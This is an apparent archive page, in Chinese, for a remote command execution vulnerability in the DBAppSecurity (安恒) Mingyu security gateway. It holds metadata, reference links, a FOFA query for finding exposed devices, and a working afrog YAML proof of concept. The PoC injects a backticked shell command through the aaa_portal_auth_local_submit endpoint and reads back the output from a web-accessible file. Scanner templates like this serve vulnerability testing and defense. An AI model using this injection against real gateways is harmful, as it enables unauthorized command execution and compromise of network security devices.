---
title: 'dbappsecurity-mingyu-aaa-portal-auth-local-submit-rce: 安恒 明御安全网关 aaa_portal_auth_local_submit 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: 安恒
product: 安恒 明御安全网关aaa portal auth local submit
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dbappsecurity-mingyu-aaa-portal-auth-local-submit-rce.yaml
biupoc_url: https://poc.biu.life/ti/UfhrOgBYCCDv5xvwT-cCc5yHwYJW3xLo2AZ8uLf410zpIYKdW2of_FocF09lG1UoeIk24Mw_WMIb5KSMECGDmY7c21Fbh_cNb8fzLNlTU5LB-N9XJ-44b2W7yFUYv5mTR4kYRfcszn2QNOcld52z9-7yqied9ERrbBUAbEH_3Z8iNjqQL05S3pzoTrbHqtNjjRk
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%AE%89%E6%81%92-%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-aaa_portal_auth_local_submit-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/650735787
- https://lmboke.com/archives/an-heng-ming-yu-an-quan-wang-guan-yuan-cheng-ming-ling-zhi-xing-lou-dong
- https://blog.csdn.net/m0_71285176/article/details/135504237
- https://www.ddpoc.com/DVB-2023-5062.html
- https://github.com/anfugui/11111/blob/main/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2342959.html
- https://github.com/luck-ying/Library-POC/blob/master/2023HW/2023.8.15/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3aaa_portal_auth_local_submit%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.py
---

# dbappsecurity-mingyu-aaa-portal-auth-local-submit-rce: 安恒 明御安全网关 aaa_portal_auth_local_submit 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UfhrOgBYCCDv5xvwT-cCc5yHwYJW3xLo2AZ8uLf410zpIYKdW2of_FocF09lG1UoeIk24Mw_WMIb5KSMECGDmY7c21Fbh_cNb8fzLNlTU5LB-N9XJ-44b2W7yFUYv5mTR4kYRfcszn2QNOcld52z9-7yqied9ERrbBUAbEH_3Z8iNjqQL05S3pzoTrbHqtNjjRk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：安恒 明御安全网关aaa portal auth local submit
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

安恒 明御安全网关 aaa_portal_auth_local_submit 存在远程命令执行漏洞，攻击者通过漏洞可以获取服务器权限fofa: body="/webui/images/basic/login/" && title=="明御安全网关"

## PoC

```yaml
id: dbappsecurity-mingyu-aaa-portal-auth-local-submit-rce

info:
  name: 安恒 明御安全网关 aaa_portal_auth_local_submit 远程命令执行漏洞
  author: zan8in
  severity: critical
  verified: true
  description: |-
    安恒 明御安全网关 aaa_portal_auth_local_submit 存在远程命令执行漏洞，攻击者通过漏洞可以获取服务器权限 
    fofa: body="/webui/images/basic/login/" && title=="明御安全网关"
  tags: dbappsecurity,mingyu,rce
  created: 2023/09/05

set:
  r1: randomLowercase(10)
rules:
  r0:
    request:
      method: GET
      path: /webui/?g=aaa_portal_auth_local_submit&bkg_flag=0&suffix=%60id+%3E/usr/local/webui/{{r1}}.txt%60
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{r1}}.txt
    expression: response.status == 200 && "((u|g)id|groups)=[0-9]{1,4}\\([a-z0-9]+\\)".bmatches(response.body)
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_dbappsecurity-mingyu-aaa-portal-auth-local-submit-rce-安恒-明御安全网关-aaa-portal-auth-local-subm.yaml`](../../pocs/2025/2025_dbappsecurity-mingyu-aaa-portal-auth-local-submit-rce-安恒-明御安全网关-aaa-portal-auth-local-subm.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/dbappsecurity-mingyu-aaa-portal-auth-local-submit-rce.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%AE%89%E6%81%92-%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3-aaa_portal_auth_local_submit-%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://zhuanlan.zhihu.com/p/650735787
- https://lmboke.com/archives/an-heng-ming-yu-an-quan-wang-guan-yuan-cheng-ming-ling-zhi-xing-lou-dong
- https://blog.csdn.net/m0_71285176/article/details/135504237
- https://www.ddpoc.com/DVB-2023-5062.html
- https://github.com/anfugui/11111/blob/main/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2342959.html
- https://github.com/luck-ying/Library-POC/blob/master/2023HW/2023.8.15/%E5%AE%89%E6%81%92%E6%98%8E%E5%BE%A1%E5%AE%89%E5%85%A8%E7%BD%91%E5%85%B3aaa_portal_auth_local_submit%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.py
